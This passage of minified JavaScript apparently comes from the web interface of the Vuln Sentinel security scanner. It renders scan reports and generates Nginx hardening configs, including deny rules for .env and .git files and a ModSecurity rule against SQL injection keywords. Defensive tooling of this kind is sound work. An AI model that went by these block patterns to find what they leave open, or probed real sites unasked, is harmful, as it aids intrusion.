公开信息</div>"}),n+="</div></div>"),N.length>0&&(n+='<div style="font-size:12px;line-height:2">',N.forEach(function(U){U.protected?n+='<div style="color:var(--success)">'+w(U.path)+' <span style="color:var(--text-lighter)">['+U.status+"]</span>  已保护</div>":n+='<div style="color:var(--text-lighter)">'+w(U.path)+' <span style="color:var(--text-lighter)">['+U.status+"]</span></div>"}),n+="</div>"),n+="</div>"}if(e.crawled_pages&&e.crawled_pages.length>0&&(n+='<div class="card fade-in-up" style="animation-delay:0.38s">',n+='<div class="card-title"> 爬取页面 ('+e.crawled_pages.length+" 页)</div>",n+='<div style="font-size:12px;line-height:2;max-height:200px;overflow-y:auto">',e.crawled_pages.forEach(function(d){n+='<div style="display:flex;align-items:center;gap:6px;padding:4px 0;border-bottom:1px solid var(--border-light)">',n+='<span style="color:'+(d.status===200?"var(--success)":"var(--warning)")+';font-weight:600;min-width:30px">['+d.status+"]</span>",n+='<span style="flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap" title="'+w(d.url)+'">'+w(d.url)+"</span>",d.forms>0&&(n+='<span style="color:var(--warning);font-size:12px">'+d.forms+" 表单</span>"),d.inputs>0&&(n+='<span style="color:var(--primary);font-size:12px">'+d.inputs+" 输入框</span>"),n+="</div>"}),n+="</div></div>"),e.vuln_tests&&e.vuln_tests.length>0){let d=e.vuln_tests.filter(function(J){return J.vulnerable}).length,B=e.vuln_tests.length;n+='<div class="card fade-in-up" style="animation-delay:0.40s">',n+='<div class="card-title"> 参数与表单验证</div>',n+='<div style="display:flex;gap:12px;margin-bottom:10px;font-size:13px">',n+='<span style="color:var(--text-secondary)">检测项总数: <strong>'+B+"</strong></span>",n+='<span style="color:'+(d>0?"var(--danger)":"var(--success)")+'">发现漏洞: <strong>'+d+"</strong></span>",n+="</div>",n+='<div style="font-size:12px;line-height:1.8;max-height:180px;overflow-y:auto">',e.vuln_tests.forEach(function(J){let N=J.vulnerable?"var(--danger)":"var(--text-lighter)",U=(J.vulnerable,"");n+='<div style="color:'+N+';padding:2px 0">',n+=U+" ["+J.type+"] "+w(J.param)+"="+w(J.payload)+" ("+w(J.url.substring(0,50))+"...)</div>"}),n+="</div></div>"}e.scan_type==="deep"&&(n+='<div style="text-align:center;margin:12px 0">',n+='<span style="display:inline-block;padding:4px 14px;background:rgba(75,110,175,0.1);color:var(--primary);border-radius:2px;font-size:12px;font-weight:600">深度扫描模式 - 含参数与表单验证</span>',n+="</div>");let C=e.findings.filter(function(d){return d.owasp==="A05 安全配置错误"||d.owasp==="A02 加密机制失效"||d.name.indexOf("缺少")===0});C.length>0&&(n+='<div class="card fade-in-up" style="animation-delay:0.42s">',n+='<div class="card-title"> 一键生成修复配置</div>',n+='<p style="font-size:13px;color:var(--text-secondary);margin-bottom:10px">检测到 '+C.length+" 个配置类问题，可自动生成 Nginx 修复配置。</p>",n+='<div class="fixer-btns">',n+='<button class="fixer-btn primary" onclick="goToFixerWithScanResult()"> 生成修复配置</button>',n+='<div class="report-download-dropdown">',n+='<button class="pdf-download-btn" onclick="toggleReportDropdown()"> 下载报告 <span style="font-size:11px">▼</span></button>',n+='<div class="report-dropdown-menu" id="report-dropdown">',n+=`<div onclick="downloadReport('pdf');toggleReportDropdown()" style="padding:8px 14px;cursor:pointer;font-size:13px;display:flex;align-items:center;gap:8px" onmouseover="this.style.background='var(--bg-secondary)'" onmouseout="this.style.background='transparent'">`,n+='<span>PDF</span><span>PDF 格式</span><span style="margin-left:auto;font-size:12px;color:var(--text-secondary)">适合打印存档</span>',n+="</div>",n+=`<div onclick="downloadReport('html');toggleReportDropdown()" style="padding:8px 14px;cursor:pointer;font-size:13px;display:flex;align-items:center;gap:8px" onmouseover="this.style.background='var(--bg-secondary)'" onmouseout="this.style.background='transparent'">`,n+='<span>HTML</span><span>HTML 格式</span><span style="margin-left:auto;font-size:12px;color:var(--text-secondary)">精美可交互</span>',n+="</div>",n+="</div></div>",n+='<button class="fixer-btn success" id="verify-fix-btn" onclick="verifyFix()"> 验证修复效果</button>',n+="</div>",n+="</div>"),n+='<div class="card fade-in-up" style="animation-delay:0.7s;background:#3c3f41,rgba(115,201,144,0.02));border:1px solid rgba(115,201,144,0.2);text-align:center">',n+='<h3 class="card-title" style="color:var(--success)"> 扫描完成</h3>',n+='<p style="color:var(--text-secondary);margin-bottom:16px">将修复配置应用到服务器后，点击下方按钮重新扫描验证效果</p>',n+='<div style="display:flex;gap:10px;justify-content:center;flex-wrap:wrap">',n+='<button class="btn btn-primary" onclick="verifyFix()"> 验证修复效果</button>',n+='<button class="btn btn-secondary" onclick="shareResult()"> 分享报告</button>',n+=`<button class="btn btn-secondary" onclick="downloadReport('pdf')"> 下载 PDF</button>`,n+="</div>",n+="</div>",n+='<div class="card fade-in-up" style="animation-delay:0.72s;background:#3c3f41,rgba(168,85,247,0.04));border:1px solid rgba(75,110,175,0.2)">',n+='<div class="card-title"> PDF 报告内容说明</div>',n+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.8">',n+="<div> <strong>风险摘要</strong>：确认漏洞数 / 疑似风险数 / 配置缺失数总览</div>",n+="<div> <strong>证据详情</strong>：每个 finding 的响应头值、敏感路径内容片段、WAF 检测依据</div>",n+="<div> <strong>建议</strong>：按服务器类型（Nginx、Apache、Express、Flask、Spring Boot、Cloudflare）分类的修复配置，含优先级排序</div>",n+="<div> <strong>复测结果</strong>：上次 vs 本次分数对比、新增问题、已修复问题列表</div>",n+="<div> <strong>评分变化</strong>：如有历史记录，展示分数变化趋势</div>",n+="</div>",n+='<div style="margin-top:10px;text-align:center">',n+=`<button class="btn btn-primary" onclick="downloadReport('pdf')"> 下载 PDF 报告</button>`,n+="</div>",n+="</div>";let R=e.sensitive_paths?e.sensitive_paths.filter(function(d){return d.exposed}).length:0,O=e.sensitive_paths?e.sensitive_paths.filter(function(d){return d.suspect}).length:0,j=e.sensitive_paths?e.sensitive_paths.filter(function(d){return d.info}).length:0,P=e.findings?e.findings.filter(function(d){return d.name.indexOf("缺少")===0}).length:0,H=e.findings?e.findings.filter(function(d){return d.type==="config"&&d.name.indexOf("缺少")!==0}).length:0,K=[];if(R>0?K.push("发现 "+R+" 个确认级敏感文件泄露"):K.push("未发现确认级敏感文件泄露"),O>0&&K.push("检测到 "+O+" 个疑似 WAF/登录页响应"),P>0||H>0){let d=P+H;K.push("另有 "+d+" 项安全响应头/配置缺失")}let E=K.join("，")+"。";n+='<div class="card fade-in-up" style="animation-delay:0.72s;background:#3c3f41,rgba(168,85,247,0.04));border:1px solid rgba(75,110,175,0.2)">',n+='<div class="card-title"> 扫描总评</div>',n+='<div style="font-size:14px;line-height:1.8;font-weight:500">'+w(E)+"</div>",n+='<div style="margin-top:10px;font-size:12px;line-height:2">',R>0&&(n+='<div style="color:var(--danger)"> 确认漏洞：'+R+" 个敏感文件可直接访问，需立即修复</div>"),O>0&&(n+='<div style="color:var(--warning)">疑似风险：'+O+" 个路径返回 200，但内容命中 WAF/登录页/反爬特征，因此不判定为真实泄露，建议复核</div>"),j>0&&(n+='<div style="color:var(--primary)">信息： 公开信息：'+j+" 个路径为公开协议文件（如 robots.txt），仅作为信息项展示</div>"),P>0&&(n+='<div style="color:var(--text-secondary)">&#x2022; 配置缺失：'+P+" 个安全响应头未配置</div>"),n+="</div>",e.restricted?(n+='<div style="margin-top:10px;padding:8px 12px;background:rgba(240,167,50,0.1);border-radius:2px;color:var(--warning);font-size:12px;line-height:1.6">',n+="<strong>受限扫描提示</strong><br/>",n+="目标存在 WAF / CDN / 登录 / 反爬限制，可能影响结果完整性。建议优先扫主域名，必要时先完成验证。",n+="</div>"):R===0&&O===0&&(P>0||H>0)&&(n+='<div style="margin-top:10px;padding:8px 12px;background:rgba(115,201,144,0.08);border-radius:2px;color:var(--success);font-size:12px">',n+=" 未发现敏感文件泄露，整体风险可控。建议优先补充缺失的安全响应头以提升评分。",n+="</div>"),n+="</div>",(function(){let d="",B="",J=!1,N="",U="",q=!1,ie="",A="",L=!1,te=e.findings.some(function(re){return re.type==="exposed"||re.name&&re.name.indexOf("敏感路径")>=0}),Y=e.findings.some(function(re){return re.severity==="high"&&re.name&&(re.name.indexOf("HSTS")>=0||re.name.indexOf("CSP")>=0)}),X=e.findings.some(function(re){return(re.severity==="medium"||re.severity==="low")&&re.type==="config"}),ve=e.findings.some(function(re){return re.name&&re.name.indexOf("Server")>=0}),se=e.findings.filter(function(re){return re.severity==="high"&&re.name&&re.name.indexOf("缺少")===0}),le=e.findings.filter(function(re){return(re.severity==="medium"||re.severity==="low")&&re.name&&re.name.indexOf("缺少")===0});if(te?(d="修复 exposed 敏感路径（限制 .env/.git 等文件访问）",B="预计提升 20 分",J=!1):Y?(d="修复 high severity 响应头缺失（CSP / HSTS）",B="预计提升 15 分",J=!1):(d="无紧急暴露路径，响应头配置良好",B="保持当前状态",J=!0),X||ve||le.length>0){let re=[];le.length>0&&re.push("补充 "+le.length+" 个 medium/low 响应头"),ve&&re.push("隐藏 Server 版本信息"),N=re.join(" + ")||"检查并优化配置项",U="预计提升 8 分",q=!1}else N="medium/low 配置已完善，Server 信息已隐藏",U="无需操作",q=!0;ie="生成修复配置后重新扫描，确认分数提升",A="验证闭环",L=J&&q;let oe=function(re){return re?'<span style="display:inline-flex;align-items:center;gap:4px;background:rgba(115,201,144,0.15);color:#73c990;border:1px solid rgba(115,201,144,0.3);border-radius:2px;padding:2px 10px;font-size:12px;font-weight:600"> 已完成</span>':'<span style="display:inline-flex;align-items:center;gap:4px;background:rgba(240,167,50,0.15);color:#f0a732;border:1px solid rgba(240,167,50,0.3);border-radius:2px;padding:2px 10px;font-size:12px;font-weight:600"> 未开始</span>'};n+='<div class="card fade-in-up" style="animation-delay:0.75s;background:#3c3f41,rgba(16,185,129,0.04));border:1px solid rgba(115,201,144,0.2)">',n+='<div class="card-title"> 修复优先级路线</div>',n+='<div style="display:flex;flex-direction:column;gap:10px">',n+='<div style="background:rgba(0,0,0,0.15);border:1px solid rgba(115,201,144,0.15);border-radius:2px;padding:12px 14px">',n+='<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:6px">',n+='<strong style="font-size:13px;color:#73c990">1. 第一步（立即）</strong>',n+=oe(J),n+="</div>",n+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.6">'+d+"</div>",n+='<div style="margin-top:6px;font-size:12px;color:#73c990;font-weight:600">'+B+"</div>",n+="</div>",n+='<div style="text-align:center;color:rgba(115,201,144,0.6);font-size:16px">-></div>',n+='<div style="background:rgba(0,0,0,0.15);border:1px solid rgba(115,201,144,0.15);border-radius:2px;padding:12px 14px">',n+='<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:6px">',n+='<strong style="font-size:13px;color:#73c990">2. 第二步（今天）</strong>',n+=oe(q),n+="</div>",n+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.6">'+N+"</div>",n+='<div style="margin-top:6px;font-size:12px;color:#73c990;font-weight:600">'+U+"</div>",n+="</div>",n+='<div style="text-align:center;color:rgba(115,201,144,0.6);font-size:16px">-></div>',n+='<div style="background:rgba(0,0,0,0.15);border:1px solid rgba(115,201,144,0.15);border-radius:2px;padding:12px 14px">',n+='<div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:6px">',n+='<strong style="font-size:13px;color:#73c990">3. 第三步（复测）</strong>',n+=oe(L),n+="</div>",n+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.6">'+ie+"</div>",n+='<div style="margin-top:6px;font-size:12px;color:#73c990;font-weight:600">'+A+"</div>",n+="</div>",n+="</div></div>"})(),n+='<div style="margin-top:20px;padding:16px;background:var(--bg-secondary);border-radius:2px;font-size:12px;color:var(--text-secondary)">',n+='<div style="font-weight:600;margin-bottom:8px">交付说明</div>',n+="<div>本次交付覆盖：HTTPS/TLS 配置、安全响应头（HSTS/CSP/X-Frame-Options 等 15+ 项）、Cookie 安全属性、CORS 策略、敏感路径暴露、登录态与重定向风险、弱口令与限流策略、XSS / SQL 注入 / SSRF 线索识别、WAF 识别。</div>",n+='<div style="margin-top:4px">不进行：破坏性攻击、主动利用、授权外目标测试和深度渗透动作。</div>',n+='<div style="margin-top:4px;color:var(--text-light)">如需更全面的安全评估，可在当前报告基础上追加专项复测或人工审计。</div>',n+='<div style="margin-top:8px;font-weight:600">如何验收</div>',n+="<div>每个发现项都附有请求、响应、命中签名和摘要信息。建议先看证据，再结合二次扫描结果和原始响应确认；复测后重新扫描，对比评分和证据变化即可验证效果。</div>",n+='<div style="margin-top:8px;font-weight:600">证据分层</div>',n+="<div>“已验证”表示证据充分；“建议复核”表示线索较强但仍建议人工确认；“待人工复核”表示命中线索较弱，需人工再看一眼。</div>",n+='<div style="margin-top:8px;font-weight:600">适用范围</div>',n+="<div>本报告覆盖 HTTP/TLS 配置、安全响应头、Cookie 标记、CORS、敏感路径、登录态/重定向线索、基础注入线索和 WAF 识别，不包含破坏性利用或深度渗透动作。</div>",n+='<div style="margin-top:8px;font-weight:600">交付声明</div>',n+="<div>本报告由 Vuln Sentinel 自动生成，仅反映扫描时刻的目标配置状况，可用于客户交付、项目验收和修复跟踪，不构成完整安全审计结论。</div>",n+="</div>";let $=document.getElementById("result-content");if(!$){setTimeout(function(){Ht(e)},0);return}$.innerHTML=n,Kn(e),Yn(e.score)}catch(t){console.error("renderResult error:",t);let i=document.getElementById("result-content");i&&(i.innerHTML='<div class="card" style="text-align:center;padding:40px 20px"><div style="font-size:48px;margin-bottom:12px">!</div><h3 style="color:var(--danger);margin-bottom:8px">报告渲染出错</h3><p style="color:var(--text-secondary);font-size:13px;margin-bottom:16px">页面在渲染扫描报告时遇到问题，但扫描数据本身是完整的。</p><p style="color:var(--text-lighter);font-size:12px;margin-bottom:16px">错误信息：'+w(t.message||String(t))+'</p><button class="btn btn-primary" onclick="location.reload()"> 刷新页面重试</button></div>')}}function Da(){if(!ce||!ce.redirect_reason){I("无法识别跳转目标地址");return}let t=ce.redirect_reason.match(/https?:\/\/[^\s\)]+/);if(t&&t[0]){let i=t[0],r=document.getElementById("scan-url");r&&(r.value=i),Gi()}else I("无法识别跳转目标地址")}function Ua(){if(!ce||!ce.scan_id){I("当前结果暂不支持分享");return}pe("/api/history?limit=1").then(function(e){return e.json()}).then(function(e){let t=((e.data||e).history||[])[0];if(!t||!t.share_id){I("分享链接生成失败");return}let i=window.location.origin+"/api/share/"+t.share_id;navigator.clipboard&&navigator.clipboard.writeText?navigator.clipboard.writeText(i).then(function(){I("分享链接已复制到剪贴板")}):prompt("复制以下分享链接：",i)})}function qa(){let e='<div class="card fade-in-up" style="background:#3c3f41,rgba(168,85,247,0.04));border:1px solid rgba(75,110,175,0.2);text-align:center">';e+='<div style="font-size:18px;margin-bottom:8px"></div>',e+='<div style="font-size:15px;font-weight:700;margin-bottom:6px">客户交付报告已生成</div>',e+='<div style="font-size:12px;color:var(--text-secondary);line-height:1.7;margin-bottom:12px">',e+="报告包含以下内容：<br>",e+=" 风险摘要（已验证、建议复核、待人工复核）<br>",e+=" 证据清单（响应头值、敏感路径片段、置信度、WAF 检测依据）<br>",e+=" 修复建议（按业务优先级分类，含处置顺序）<br>",e+=" 复测结果（上次与本次分数对比、新增与已修复问题）<br>",e+=" 评分变化趋势（如有历史记录）",e+="</div>",e+=`<button class="btn btn-primary" onclick="downloadReport('pdf')"> 立即下载 PDF</button>`,e+="</div>";let t=document.getElementById("result-content");t&&t.insertAdjacentHTML("afterbegin",e)}function Wa(e){pr(e)}function pr(e){document.querySelectorAll(".result-list-item").forEach(function(r){r.classList.remove("active")});let t=document.getElementById("finding-list-"+e);t&&t.classList.add("active"),document.querySelectorAll(".finding-detail").forEach(function(r){r.classList.remove("active")});let i=document.getElementById("finding-detail-"+e);i&&i.classList.add("active")}function Za(){fe("gen-fix-btn",!0);try{if(!ce){fe("gen-fix-btn",!1);return}let e=document.getElementById("gen-fix-input"),t=document.getElementById("gen-fix-output");if(!e||!t){fe("gen-fix-btn",!1);return}let i=e.value.trim();if(!i){t.innerHTML='<div style="color:var(--warning);font-size:13px;margin-top:8px">请输入服务器配置内容</div>',fe("gen-fix-btn",!1);return}let r=Xa(ce.findings,i);t.innerHTML='<div style="margin-top:14px"><div class="finding-section"><h4>复测后配置</h4><div class="code-block">'+w(r.fixed)+`</div></div><div class="fixer-btns" style="margin-top:10px"><button class="fixer-btn success" onclick="copyText(this, '`+btoa(encodeURIComponent(r.fixed))+`')"> 复制配置</button></div></div>`}catch(e){console.error("generateFixFromResult error:",e);let t=document.getElementById("gen-fix-output");t&&(t.innerHTML='<div style="color:var(--danger);font-size:13px;margin-top:8px">错误： 生成失败：'+w(e.message||String(e))+"</div>")}finally{fe("gen-fix-btn",!1)}}function Xa(e,t){try{Array.isArray(e)||(e=[]),typeof t!="string"&&(t="");let i=t,r=/server\s*\{/.test(i);r||(i=`server {
    listen 80;
    server_name example.com;
    root /var/www/html;
    index index.html;

`);let s=[],a=[];if(e.forEach(function(o){let n=o.name||"",l=o.type||"config",u=String(l||"").toLowerCase(),h=o.fix||"";n.indexOf("缺少 ")===0&&(n.indexOf("HSTS")>=0||n.indexOf("CSP")>=0||n.indexOf("X-Frame")>=0||n.indexOf("X-Content")>=0||n.indexOf("Referrer")>=0||n.indexOf("Permissions")>=0)?h&&s.push(h):n.indexOf("敏感路径")>=0||n.indexOf("敏感文件")>=0?a.push(`location ~ /(.env|.git|.*.sql|.*.zip|.*.bak) {
    deny all;
    return 403;
}`):n.indexOf("信息泄露")>=0||n.indexOf("Server")>=0?s.push("server_tokens off;"):n.indexOf("Cookie")>=0?s.push("proxy_cookie_path / /; HttpOnly; Secure; SameSite=Strict;"):n.indexOf("CORS")>=0?s.push("add_header Access-Control-Allow-Origin 'https://your-domain.com' always;"):(u==="xss"||n.toLowerCase().indexOf("xss")>=0)&&h?s.push(`add_header Content-Security-Policy "default-src 'self'; script-src 'self'" always;`):(u==="csrf"||n.toLowerCase().indexOf("csrf")>=0||n.toLowerCase().indexOf("xsrf")>=0)&&h?a.push("# CSRF: enforce token validation, SameSite cookies, and Origin/Referer checks."):(u==="traversal"||n.toLowerCase().indexOf("path traversal")>=0||n.indexOf("目录穿越")>=0)&&h?a.push("# Traversal: normalize paths and restrict access to an allowed base directory."):(u==="ssrf"||n.toLowerCase().indexOf("ssrf")>=0)&&h?a.push("# SSRF: validate targets, block private IP ranges, and resolve DNS before fetching."):(u==="auth_weakness"||n.indexOf("认证")>=0||n.indexOf("登录")>=0)&&h?a.push("# Authentication: add CSRF tokens, secure cookies, X-Frame-Options, and centralized auth middleware."):(u==="bruteforce_protection"||n.indexOf("防爆破")>=0||n.indexOf("限流")>=0)&&h?a.push("# Brute force protection: add login throttling, account lockout, CAPTCHA/2FA, and audit logging."):(u==="unauthorized_access"||n.indexOf("未授权")>=0||n.indexOf("越权")>=0)&&h?a.push("# Unauthorized access: protect sensitive routes with authentication and object-level authorization."):(u==="api_auth_missing"||n.indexOf("API 鉴权")>=0)&&h?a.push("# API authorization: require authentication and object-level authorization for every sensitive endpoint."):(u==="sensitive_config_exposure"||n.indexOf("敏感配置")>=0)&&h?a.push("# Sensitive config: deny access to .env/.git/backups and remove secrets from public artifacts."):(u==="clickjacking"||n.indexOf("点击劫持")>=0||n.indexOf("X-Frame-Options")>=0)&&h?a.push("# Clickjacking: set X-Frame-Options or frame-ancestors to block unauthorized embedding."):(u==="file_upload"||n.indexOf("文件上传")>=0||n.indexOf("上传")>=0)&&h?a.push("# File upload: restrict extensions, verify MIME type, scan content, and store uploads outside web root."):(u==="logic_bypass"||n.indexOf("逻辑绕过")>=0||n.indexOf("业务绕过")>=0)&&h?a.push("# Logic bypass: enforce server-side state checks, step order, and authorization at every transition."):(u==="cmdi"||n.toLowerCase().indexOf("command injection")>=0||n.indexOf("命令注入")>=0)&&h?a.push("# Command injection: avoid shell=True, use argument arrays, and whitelist every executable argument."):(u==="xxe"||n.toLowerCase().indexOf("xxe")>=0||n.indexOf("xml external entity")>=0)&&h?a.push("# XXE: disable DTD and external entities, and use safe XML parser settings."):(u==="idor"||n.toLowerCase().indexOf("idor")>=0||n.indexOf("对象级")>=0)&&h?a.push("# IDOR: enforce object-level authorization on every record lookup."):(u==="deserialization"||n.toLowerCase().indexOf("deserialization")>=0||n.indexOf("反序列化")>=0)&&h?a.push("# Deserialization: forbid untrusted object graphs, add allowlists, and sign payloads before loading."):(u==="ssti"||n.indexOf("模板注入")>=0)&&h?a.push("# Template engine: enable auto-escaping and never concatenate user input into expressions."):(u==="open_redirect"||n.indexOf("开放重定向")>=0)&&h?a.push("# Redirects: validate targets against a whitelist and allow only trusted relative paths."):u==="sqli"&&h&&a.push('# ModSecurity: SecRule ARGS "(OR|UNION)" "deny,status:403"')}),s.length>0||a.length>0)if(r){let o=i.lastIndexOf("}"),n=i.substring(0,o),l=i.substring(o);s.length>0&&(n+=`
    # === 安全响应头（由漏洞哨兵生成） ===
`,s.forEach(function(u){u.split(`
`).forEach(function(c){c.trim()&&(n+="    "+c.trim()+`
`)})})),a.length>0&&(n+=`
    # === 拦截规则（由漏洞哨兵生成） ===
`,a.forEach(function(u){n+="    "+u+`
`})),i=n+l}else s.forEach(function(o){i+=o+`
`}),a.forEach(function(o){i+=o+`
`}),i+=`}
`;return{fixed:i}}catch(i){return console.error("generateFixFromFindings error:",i),{fixed:t||"",error:i.message||String(i)}}}function Va(){if(!ce){I("请先完成扫描");return}fe("goto-fixer-btn",!0),Be("fixer"),I("正在生成修复方案...");let e=ce.url;pe("/api/fix",{method:"POST",body:JSON.stringify({url:e})}).then(function(t){return t.json()}).then(function(t){if(fe("goto-fixer-btn",!1),t.success)Ke=t.fixes,Mi(t.fixes,t.score);else{let i=document.getElementById("fixer-result");i&&(i.innerHTML='<div class="card"><p style="color:var(--danger)">生成失败: '+w(Je(t))+"</p></div>")}}).catch(function(t){fe("goto-fixer-btn",!1);let i=ur(ce.findings);Ke=i,Mi(i,ce.score)})}function ur(e){try{Array.isArray(e)||(e=[]);let t={nginx:[],apache:[],express:[],flask:[],spring_boot:[],cloudflare:[],python:[],nodejs:[]};return e.forEach(function(i){let r=i.fix||"";r&&(t.nginx.push(r),t.apache.push(r.replace("add_header","Header set").replace("always;","")),t.express.push("// "+i.name+": "+r.substring(0,60)),t.flask.push("# "+i.name+": "+r.substring(0,60)),t.spring_boot.push("// "+i.name+": "+r.substring(0,60)),t.cloudflare.push("# "+i.name+": "+r.substring(0,60)),t.python.push("# "+i.name+": "+r.substring(0,60)),t.nodejs.push("// "+i.name+": "+r.substring(0,60)))}),t}catch(t){return console.error("generateLocalFixes error:",t),{nginx:[],apache:[],express:[],flask:[],spring_boot:[],cloudflare:[],python:[],nodejs:[]}}}function Mi(e,t){try{(!e||typeof e!="object")&&(e={nginx:[],python:[],nodejs:[],apache:[]});let i=document.getElementById("fixer-scan-prompt"),r=document.getElementById("fixer-lang-tabs"),s=document.getElementById("fixer-result");if(i&&(i.style.display="none"),r&&(r.style.display="block"),!s)return;let a="",o={nginx:"Nginx",python:"Python (Flask)",nodejs:"Node.js (Express)",apache:"Apache"},n={nginx:"",python:"",nodejs:"",apache:""},l=Jn,u=e[l]||[];if(a+='<div class="card fade-in-up">',a+='<div class="card-title">'+n[l]+" "+o[l]+" 修复代码</div>",a+='<div style="font-size:12px;color:var(--text-lighter);margin-bottom:10px">共 '+u.length+" 条建议，评分: "+(typeof t=="number"&&!isNaN(t)?t:0)+"</div>",u.length===0)a+='<p style="color:var(--success);font-size:13px"> 未检测到需要修复的配置问题</p>';else{let h=u.map(function(c){return typeof c=="string"?c:c&&typeof c=="object"?c.code||"":String(c)}).join(`

`);a+='<div class="code-block" style="max-height:400px;overflow-y:auto">'+w(h)+"</div>",a+='<div class="fixer-btns" style="margin-top:12px">',a+=`<button class="fixer-btn success" onclick="copyFixCodeByLang('`+l+`')"> 复制代码</button>`,a+=`<button class="fixer-btn primary" onclick="downloadFixCode('`+l+`')"> 下载文件</button>`,a+="</div>"}a+='<div style="margin-top:16px;padding-top:12px;border-top:1px solid var(--border-light)">',a+='<div style="font-size:12px;color:var(--text-lighter);margin-bottom:8px">其他语言修复方案：</div>',["nginx","python","nodejs","apache"].forEach(function(h){if(h===l)return;let c=(e[h]||[]).length;a+='<div style="display:flex;justify-content:space-between;padding:4px 0;font-size:13px">',a+="<span>"+n[h]+" "+o[h]+"</span>",a+='<span style="color:var(--text-lighter)">'+c+" 条修复</span>",a+="</div>"}),a+="</div>",a+="</div>",s.innerHTML=a}catch(i){console.error("renderFixResult error:",i);let r=document.getElementById("fixer-result");r&&(r.innerHTML='<div class="card"><p style="color:var(--danger)">渲染修复结果失败: '+w(i.message||String(i))+"</p></div>")}}function Ga(e){Jn=e,document.querySelectorAll(".lang-tab").forEach(function(t){t.dataset.lang===e?t.className="fixer-btn primary lang-tab active":t.className="fixer-btn secondary lang-tab"}),Ke&&Mi(Ke,ce?ce.score:0)}function Ja(e,t){t=t||"fix-",["nginx","apache","express","flask","spring_boot","cloudflare"].forEach(function(r){let s=document.getElementById(t+"tab-"+r),a=document.getElementById(t+"content-"+r);s&&a&&(r===e?(s.style.background="var(--primary)",s.style.color="#fff",s.style.borderColor="var(--primary)",a.style.display="block"):(s.style.background="transparent",s.style.color="var(--text-secondary)",s.style.borderColor="var(--border)",a.style.display="none"))})}function Ki(e){return Array.isArray(e)?e.map(function(t){return typeof t=="string"?t:t&&typeof t=="object"?t.code||"":String(t)}).join(`

`):""}function Ka(e){if(!Ke)return;let t=Ki(Ke[e]||[]);Ft(t),I("已复制 "+e+" 修复代码")}function Ya(e){if(!Ke)return;let t=Ki(Ke[e]||[]),r="security-fix."+({nginx:"conf",python:"py",nodejs:"js",apache:"conf"}[e]||"txt"),s=new Blob([t],{type:"text/plain"}),a=URL.createObjectURL(s),o=document.createElement("a");o.href=a,o.download=r,document.body.appendChild(o),o.click(),document.body.removeChild(o),URL.revokeObjectURL(a),I("已下载 "+r)}async function Qa(){if(!ce){I("请先完成扫描");return}let e=Ke||ur(ce.findings),t=["nginx","apache","express","flask","spring_boot","cloudflare","python","nodejs"],i=new qs,r={product:"Vuln Sentinel",package_type:"repair_configuration_package",target:ce.url||"",generated_at:new Date().toISOString(),generated_at_local:new Date().toLocaleString("zh-CN"),scan_id:ce.scan_id||null,score:typeof ce.score=="number"?ce.score:null,findings:Array.isArray(ce.findings)?ce.findings.length:0,version:"Vuln Sentinel"};i.file("manifest.json",JSON.stringify(r,null,2)),i.file("README.txt",["Vuln Sentinel 修复配置包","目标: "+(ce.url||""),"生成时间: "+new Date().toLocaleString("zh-CN"),"","内容结构:","- manifest.json: 包信息与扫描摘要","- README.txt: 使用说明","- 各平台 .txt: 对应平台的修复片段","","说明:","- 如果某个平台文件为空，表示当前扫描结果暂未生成对应配置","- 请优先查看报告中的漏洞证据和修复说明"].join(`
`));let s=!1;t.forEach(function(l){let u=e&&e[l]?e[l]:[],h=u.length===0?`暂无适用配置片段
`:Ki(u)+`
`;u.length>0&&(s=!0),i.file(l+".txt",h)}),s||i.file("USAGE.txt",`当前扫描结果没有直接生成平台配置片段。请先查看报告中的漏洞证据与建议，再重新生成修复包。
`);let a=await i.generateAsync({type:"blob"}),o=URL.createObjectURL(a),n=document.createElement("a");n.href=o,n.download="vuln-sentinel-fixes-"+ut(ce.url)+".zip",document.body.appendChild(n),n.click(),document.body.removeChild(n),URL.revokeObjectURL(o),I("修复配置包已下载")}function eo(){if(!ce){I("请先完成扫描");return}let e=ce.url;if(!e){I("无法获取扫描 URL");return}let t=document.getElementById("verify-fix-btn");t&&(t.disabled=!0,t.textContent="验证中..."),I("正在重新扫描验证修复效果..."),pe("/api/verify-fix",{method:"POST",body:JSON.stringify({url:e})}).then(function(i){if(i.status===402)return i.json().then(function(r){return r._status=402,r});if(!i.ok)throw new Error("接口返回 "+i.status);return i.json()}).then(function(i){if(t&&(t.disabled=!1,t.textContent="验证修复效果"),gi(i)){I(ai(i),"error"),Ne();return}if(i.success){let r=ce.score,s=i.new_score,a="重新扫描完成！评分: "+r+" → "+s;s>r?a+=" (提升 "+(s-r)+" 分)":s<r?a+=" (下降 "+(r-s)+" 分)":a+=" (无变化)",I(a);let o=(ce.findings||[]).map(function(h){return h.name}),n=(i.new_findings||[]).map(function(h){return h.name}),l=o.filter(function(h){return n.indexOf(h)===-1}).length;l>0&&I("已修复 "+l+" 个安全问题");let u=Object.assign({},ce,{score:i.new_score,risk_level:i.new_risk_level,findings:i.new_findings});ce=u,Ht(u),Be("result"),Ne()}else I("验证失败: "+Je(i),"error")}).catch(function(i){t&&(t.disabled=!1,t.textContent="验证修复效果"),I("验证扫描出错: "+i.message,"error")})}function fr(e){Yi()}function to(){confirm("确定要清空所有扫描历史吗？此操作不可恢复。")&&pe("/api/history",{method:"DELETE"}).then(function(e){return e.json()}).then(function(e){I("已清空 "+(e.deleted||0)+" 条扫描历史"),Yi(),$t()}).catch(function(){I("清空失败，请检查网络","error")})}function io(){xt=!xt,He=[];let e=document.getElementById("history-compare-bar");e&&(e.style.display=xt?"flex":"none"),gr(),$t(hi)}function no(){xt=!1,He=[];let e=document.getElementById("history-compare-bar");e&&(e.style.display="none"),$t(hi)}function ro(e){let t=He.indexOf(e);if(t>=0)He.splice(t,1);else{if(He.length>=2){I("最多选择 2 条记录进行对比");return}He.push(e)}gr(),$t(hi)}function gr(){let e=document.getElementById("history-compare-count"),t=document.getElementById("history-compare-btn");e&&(e.textContent=String(He.length)),t&&(t.disabled=He.length!==2)}function so(){if(He.length!==2){I("请选择 2 条记录");return}pe("/api/history?limit=50").then(function(e){return e.json()}).then(function(e){let t=(e.data||e).history||[],i=t[He[0]],r=t[He[1]];if(!i||!r){I("记录不存在");return}let s=ao(i,r),a='<div class="card" 